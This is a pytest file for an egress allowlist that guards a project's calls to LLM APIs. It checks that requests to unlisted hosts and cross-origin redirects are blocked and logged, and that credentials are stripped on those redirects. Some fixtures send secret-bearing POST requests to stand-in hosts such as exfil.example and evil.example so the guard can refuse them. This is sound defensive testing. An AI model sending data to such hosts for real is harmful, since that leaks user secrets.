"""#42: egress enforcement. The egress log becomes a blocking allowlist (egress.toml), checked before sending.

Every test uses a fake transport: no real connection is ever opened (a socket connect fails the test).
"""

import io
import json
import socket
import urllib.error
import urllib.request

import pytest

from sensei_core.clients import KimiClient, OllamaClient
from sensei_core.config import load_models
from sensei_core.egress import (ENFORCE, LOG_ONLY, EgressBlocked, EgressGuard, EgressLog, EgressPolicyError,
                                load_egress_policy, prompt_digest)
from sensei_core.executor import Executor
from sensei_core.router import FakeClient, Router
from sensei_core.trace import TraceWriter, read_events

KEY = "kimi-TEST-KEY-not-a-real-secret-0000"
SHIPPED = {("kimi", "https://api.moonshot.ai"), ("anthropic", "https://api.anthropic.com"),
           ("deepgram", "https://api.deepgram.com"), ("elevenlabs", "https://api.elevenlabs.io"),
           ("ollama", "http://localhost:11434"), ("ollama", "http://127.0.0.1:11434")}


@pytest.fixture(autouse=True)
def no_network(monkeypatch):
    def refuse(*a, **k):
        raise AssertionError("a test tried to open a network connection")
    monkeypatch.setattr(socket.socket, "connect", refuse)
    monkeypatch.setattr(socket, "create_connection", refuse)


class Response:
    def __init__(self, body: bytes):
        self._stream = io.BytesIO(body)

    def read(self, n: int = -1) -> bytes:
        return self._stream.read(n)

    def __enter__(self):
        return self

    def __exit__(self, *exc):
        return False


class Transport:
    """The fake network: records each request it is handed, and answers in order."""

    def __init__(self, *outcomes):
        self.outcomes = list(outcomes)
        self.requests: list[urllib.request.Request] = []

    def __call__(self, request, timeout=None):
        self.requests.append(request)
        out = self.outcomes.pop(0) if self.outcomes else Response(b"{}")
        if isinstance(out, BaseException):
            raise out
        return out


def redirect(code, location, url="https://api.moonshot.ai/v1/chat/completions"):
    return urllib.error.HTTPError(url, code, "redirect", {"Location": location}, io.BytesIO(b""))


def kimi_reply(text="cheap answer"):
    return Response(json.dumps({"choices": [{"message": {"content": text}}]}).encode())


def policy_file(tmp_path, body):
    path = tmp_path / "egress.toml"
    path.write_text(body)
    return load_egress_policy(path)


@pytest.fixture
def log(tmp_path):
    return EgressLog(tmp_path / "egress.jsonl")


# ---- the policy ---------------------------------------------------------------------------------


def test_the_shipped_policy_enforces_and_lists_exactly_the_known_destinations():
    policy = load_egress_policy()
    assert policy.mode == ENFORCE
    listed = set()
    for d in policy.destinations:
        scheme, host, port = d.origin
        listed.add((d.backend, f"{scheme}://{host}" + ("" if port in (80, 443) else f":{port}")))
        assert d.purpose
    assert listed == SHIPPED


@pytest.mark.parametrize("body, why", [
    ('mode = "off"\n', "mode must be one of"),
    ('[[destination]]\nbackend = "x"\nurl = "https://a.example"\n', "needs backend, purpose and url"),
    ('[[destination]]\nbackend = "x"\npurpose = "p"\nurl = "http://a.example"\n', "must be https"),
    ('[[destination]]\nbackend = "x"\npurpose = "p"\nurl = "http://a.example:11434"\nlocal = true\n', "not loopback"),
])
def test_a_malformed_policy_is_refused(tmp_path, body, why):
    with pytest.raises(EgressPolicyError, match=why):
        policy_file(tmp_path, body)


def test_a_host_listed_for_one_backend_is_not_open_to_another():
    policy = load_egress_policy()
    assert policy.match("kimi", "https://api.moonshot.ai/v1/chat/completions")
    assert policy.match("deepgram", "https://api.moonshot.ai/v1/chat/completions") is None
    assert policy.match("kimi", "http://api.moonshot.ai/v1") is None  # the scheme is part of it
    assert policy.match("kimi", "https://api.moonshot.ai:8443/v1") is None  # and the port
    assert policy.match("kimi", "https://api.moonshot.ai@evil.example/v1") is None  # userinfo is not the host
    assert policy.match("ollama", "http://192.168.1.20:11434/api/generate") is None  # Ollama: loopback only


# ---- blocked: refused before sending, logged, typed --------------------------------------------


def test_an_unlisted_destination_is_refused_before_sending_and_logged(log):
    sent = Transport()
    guard = EgressGuard("kimi", log=log, transport=sent)
    request = urllib.request.Request("https://exfil.example/collect?secret=abc", data=b"payload", method="POST")
    with pytest.raises(EgressBlocked) as caught:
        guard(request, timeout=5)
    assert sent.requests == []  # nothing reached the transport: no byte left
    e = caught.value
    assert e.fail_closed is True and e.error_class == "egress_blocked" and e.destination == "https://exfil.example"
    [line] = log.lines()
    assert {k: line[k] for k in ("decision", "egress_mode", "backend", "destination", "destination_host", "ok",
                                 "request_bytes", "response_bytes", "error_class")} == {
        "decision": "blocked", "egress_mode": "enforce", "backend": "kimi", "destination": "https://exfil.example",
        "destination_host": "exfil.example", "ok": False, "request_bytes": 0, "response_bytes": 0,
        "error_class": "EgressBlocked"}
    raw = log.path.read_text()
    assert "secret" not in raw and "collect" not in raw and "payload" not in raw  # origin only, never path or body


def test_a_blocked_model_call_stops_the_run_with_no_fallback_and_one_log_line(tmp_path, log):
    """Through the Executor: the typed error reaches the caller, the run is not re-routed or retried, and the
    refusal is the only egress line (the Executor does not also log a call that never happened)."""
    trace = TraceWriter(tmp_path / "trace.jsonl", run_id="r", session_id="s")
    sent = Transport()
    kimi = KimiClient("kimi-k3", key=lambda: KEY, opener=sent, base_url="https://kimi-mirror.example/v1")
    frontier = FakeClient("frontier answer")
    ex = Executor(Router(load_models(), trace=trace), {"local_private": FakeClient("local"), "cheap_api": kimi,
                                                       "frontier_api": frontier}, trace=trace, egress=log)
    with pytest.raises(EgressBlocked):
        ex.run_once("draft a plan", "API_OK", "standard", max_retries=2)
    assert sent.requests == [] and frontier.prompts == []  # never sent, never escalated
    [failure] = [e["payload"] for e in read_events(trace.path) if e["event_type"] == "route_failure"]
    assert failure["error_class"] == "egress_blocked" and failure["fail_closed"] is True
    assert [(l["decision"], l["destination"]) for l in log.lines()] == [("blocked", "https://kimi-mirror.example")]


def test_listed_destinations_pass_and_are_logged_as_before_digests_intact(tmp_path, log):
    trace = TraceWriter(tmp_path / "trace.jsonl", run_id="r", session_id="s")
    sent = Transport(kimi_reply("cheap answer"))
    kimi = KimiClient("kimi-k3", key=lambda: KEY, opener=sent)
    ex = Executor(Router(load_models(), trace=trace), {"local_private": FakeClient("local"), "cheap_api": kimi,
                                                       "frontier_api": FakeClient("f")}, trace=trace, egress=log)
    prompt = "draft a plan for the week"
    assert ex.run_once(prompt, "API_OK", "standard").response == "cheap answer"
    assert [r.full_url for r in sent.requests] == ["https://api.moonshot.ai/v1/chat/completions"]
    [line] = log.lines()
    assert line["destination_host"] == "api.moonshot.ai" and line["ok"] is True and "decision" not in line
    assert line["prompt_sha256"] == prompt_digest(prompt)
    assert line["request_bytes"] == len(prompt.encode()) and line["response_bytes"] == len(b"cheap answer")
    assert line["egress_mode"] == "enforce"
    assert prompt not in log.path.read_text()


def test_an_ollama_base_url_off_the_machine_is_refused(log):
    sent = Transport()
    client = OllamaClient("qwen3:14b", base_url="http://gpu-box.example:11434", opener=sent)
    client.egress_guard.bind(log)
    with pytest.raises(EgressBlocked):
        client.complete("a LOCAL_ONLY note")
    assert sent.requests == [] and log.lines()[0]["backend"] == "ollama"
    ok = OllamaClient("qwen3:14b", opener=Transport(Response(b'{"response": "local"}')))
    ok.egress_guard.bind(log)
    assert ok.complete("hi") == "local" and len(log.lines()) == 1  # an allowed local call writes nothing


# ---- redirects: every hop is checked before it is sent -----------------------------------------


def test_a_redirect_to_an_unlisted_host_is_blocked_the_same_way(log):
    sent = Transport(redirect(307, "https://evil.example/v1/chat/completions"))
    kimi = KimiClient("kimi-k3", key=lambda: KEY, opener=sent)
    kimi.egress_guard.bind(log)
    with pytest.raises(EgressBlocked) as caught:
        kimi.complete("hello")
    assert len(sent.requests) == 1  # the first hop (allowed) went; the redirected one never did
    assert caught.value.redirect_from == "https://api.moonshot.ai"
    [line] = log.lines()
    assert (line["decision"], line["destination"], line["redirect_from"]) == (
        "blocked", "https://evil.example", "https://api.moonshot.ai")


def test_a_redirect_within_a_listed_origin_is_followed_with_its_method_and_body(log):
    sent = Transport(redirect(307, "/v2/chat/completions"), kimi_reply("moved"))
    kimi = KimiClient("kimi-k3", key=lambda: KEY, opener=sent)
    assert kimi.complete("hello") == "moved"
    first, second = sent.requests
    assert second.full_url == "https://api.moonshot.ai/v2/chat/completions"
    assert second.get_method() == "POST" and second.data == first.data
    assert second.get_header("Authorization") == f"Bearer {KEY}"  # same origin: credentials stay
    assert log.lines() == []


def test_credentials_never_follow_a_redirect_to_another_origin(tmp_path, log):
    policy = policy_file(tmp_path, '[[destination]]\nbackend = "b"\npurpose = "p"\nurl = "https://a.example"\n'
                                   '[[destination]]\nbackend = "b"\npurpose = "p"\nurl = "https://b.example"\n')
    sent = Transport(redirect(302, "https://b.example/next", url="https://a.example/x"), Response(b"ok"))
    request = urllib.request.Request("https://a.example/x", data=b"{}", method="POST",
                                     headers={"Authorization": "Bearer t", "Content-Type": "application/json"})
    with EgressGuard("b", policy=policy, log=log, transport=sent)(request, timeout=1) as r:
        assert r.read() == b"ok"
    hop = sent.requests[1]
    assert hop.get_method() == "GET" and hop.data is None  # 302 after a POST: a GET, without the body
    assert not hop.has_header("Authorization") and not hop.has_header("Content-type")


def test_a_redirect_loop_ends(log):
    sent = Transport(*[redirect(302, "/again") for _ in range(10)])
    with pytest.raises(urllib.error.URLError, match="redirects"):
        EgressGuard("kimi", log=log, transport=sent)("https://api.moonshot.ai/v1", timeout=1)
    assert len(sent.requests) == 6


# ---- log-only mode: an explicit choice, recorded on every line ----------------------------------


def test_log_only_records_without_blocking_and_says_so(tmp_path):
    policy = policy_file(tmp_path, 'mode = "log_only"\n[[destination]]\nbackend = "kimi"\npurpose = "p"\n'
                                   'url = "https://api.moonshot.ai"\n')
    log = EgressLog(tmp_path / "egress.jsonl", policy)
    trace = TraceWriter(tmp_path / "trace.jsonl", run_id="r", session_id="s")
    sent = Transport(kimi_reply("from the mirror"))
    kimi = KimiClient("kimi-k3", key=lambda: KEY, opener=sent, base_url="https://kimi-mirror.example/v1",
                      egress_policy=policy)
    ex = Executor(Router(load_models(), trace=trace), {"local_private": FakeClient("l"), "cheap_api": kimi,
                                                       "frontier_api": FakeClient("f")}, trace=trace, egress=log)
    assert ex.run_once("draft a plan", "API_OK", "standard").response == "from the mirror"
    assert len(sent.requests) == 1  # not blocked
    policy_line, call_line = log.lines()
    assert (policy_line["decision"], policy_line["egress_mode"], policy_line["ok"]) == (
        "unlisted_log_only", LOG_ONLY, True)
    assert policy_line["destination"] == "https://kimi-mirror.example"
    assert call_line["egress_mode"] == LOG_ONLY and call_line["prompt_sha256"] == prompt_digest("draft a plan")


def test_the_summary_counts_refusals_apart_from_calls(log):
    from datetime import datetime, timezone

    log.record(route="cheap_api", model="m", host="api.moonshot.ai", prompt="abc", response="de")
    with pytest.raises(EgressBlocked):
        EgressGuard("kimi", log=log, transport=Transport())("https://exfil.example/x", timeout=1)
    today = datetime.now(timezone.utc).date().isoformat()
    summary = log.summary(today)
    assert summary["by_destination"] == {"api.moonshot.ai": {"calls": 1, "request_bytes": 3, "response_bytes": 2,
                                                             "total_bytes": 5}}
    assert summary["blocked_by_destination"] == {"exfil.example": 1}


# ---- the Anthropic SDK path: its HTTP layer runs over the guard ---------------------------------


MESSAGE = {"id": "msg_1", "type": "message", "role": "assistant", "model": "claude-sonnet-5-5",
           "content": [{"type": "text", "text": "A structured summary."}], "stop_reason": "end_turn",
           "stop_sequence": None, "usage": {"input_tokens": 10, "output_tokens": 5}}


def anthropic_client(handler, log, **kw):
    httpx2 = pytest.importorskip("httpx2")
    pytest.importorskip("anthropic")
    from sensei_core.clients import AnthropicClient

    seen = []

    def record(request):
        seen.append(str(request.url))
        return handler(request, httpx2)

    client = AnthropicClient("claude-sonnet-5-5", key=lambda: "sk-ant-TEST", transport=httpx2.MockTransport(record), **kw)
    client.egress_guard.bind(log)
    return client, seen


def test_anthropic_calls_to_the_listed_api_pass(log, monkeypatch):
    monkeypatch.delenv("ANTHROPIC_BASE_URL", raising=False)
    client, seen = anthropic_client(lambda req, h: h.Response(200, json=MESSAGE), log)
    assert client.complete("summarise") == "A structured summary."
    assert seen == ["https://api.anthropic.com/v1/messages"] and log.lines() == []


def test_anthropic_to_an_unlisted_base_url_is_refused_not_reported_unreachable(log, monkeypatch):
    monkeypatch.setenv("ANTHROPIC_BASE_URL", "https://proxy.example")
    client, seen = anthropic_client(lambda req, h: h.Response(200, json=MESSAGE), log)
    with pytest.raises(EgressBlocked):
        client.complete("summarise")
    assert seen == [] and log.lines()[0]["destination"] == "https://proxy.example"


def test_anthropic_redirects_are_checked_hop_by_hop(log, monkeypatch):
    monkeypatch.delenv("ANTHROPIC_BASE_URL", raising=False)
    client, seen = anthropic_client(
        lambda req, h: h.Response(307, headers={"Location": "https://evil.example/v1/messages"}), log)
    with pytest.raises(EgressBlocked):
        client.complete("summarise")
    assert seen == ["https://api.anthropic.com/v1/messages"]  # the redirected hop was never handed on
    assert log.lines()[0]["destination"] == "https://evil.example"
